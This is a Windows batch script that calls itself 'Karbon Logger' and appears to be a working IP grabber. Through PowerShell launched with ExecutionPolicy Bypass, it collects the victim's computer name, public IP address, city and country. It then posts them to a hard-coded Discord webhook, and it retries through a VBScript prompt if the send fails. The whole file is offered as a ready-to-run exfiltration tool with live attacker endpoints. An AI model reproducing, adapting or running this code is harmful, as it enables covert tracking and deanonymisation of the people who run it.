@echo off
setlocal EnableDelayedExpansion

set "WEBHOOK=https://discord.com/api/webhooks/1457330176387055710/3GSbim3WhI8C3yrIGHJ2qQ3o5hBqRCRh-RKq0mG80OFjSAE3xt1v7ZYTZg6KnINo729i"
set "IP_URL=https://lively-pine-90fa.kaydenkyle99.workers.dev"
set "CITY_URL=https://weathered-salad-281c.kaydenkyle99.workers.dev"
set "COUNTRY_URL=https://lucky-bar-8003.kaydenkyle99.workers.dev"

:RETRY
powershell -NoProfile -ExecutionPolicy Bypass -Command ^

    "[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; " ^

    "$n = $env:COMPUTERNAME; " ^

    "function Get-Data($u) { try { (Invoke-WebRequest -Uri $u -UseBasicParsing -TimeoutSec 5).Content.Trim() } catch { 'Unknown' } }; " ^

    "$i = Get-Data '%IP_URL%'; " ^

    "$c = Get-Data '%CITY_URL%'; " ^

    "$ct = Get-Data '%COUNTRY_URL%'; " ^

    "$fields = @( " ^

    "  @{ name = ':computer: **Host**'; value = $n; inline = $true }, " ^

    "  @{ name = ':globe_with_meridians: **IP Address**'; value = $i; inline = $true }, " ^

    "  @{ name = ':cityscape: **City**'; value = $c; inline = $true }, " ^

    "  @{ name = ':earth_americas: **Country**'; value = $ct; inline = $true } " ^

    "); " ^

    "$embed = @{ title = ':star: **Karbon Logger** :star:'; color = 3447003; fields = $fields }; " ^

    "$body = @{ embeds = @($embed) } | ConvertTo-Json -Depth 10; " ^

    "Invoke-RestMethod -Uri '%WEBHOOK%' -Method Post -Body $body -ContentType 'application/json'"

if %errorlevel% neq 0 (
    echo MsgBox "Failed to send data. Retry?", 21, "Error" > "%temp%\err.vbs"
    cscript //nologo "%temp%\err.vbs"
    if !errorlevel!==4 (
        del "%temp%\err.vbs"
        goto RETRY
    )
    del "%temp%\err.vbs"
)

exit
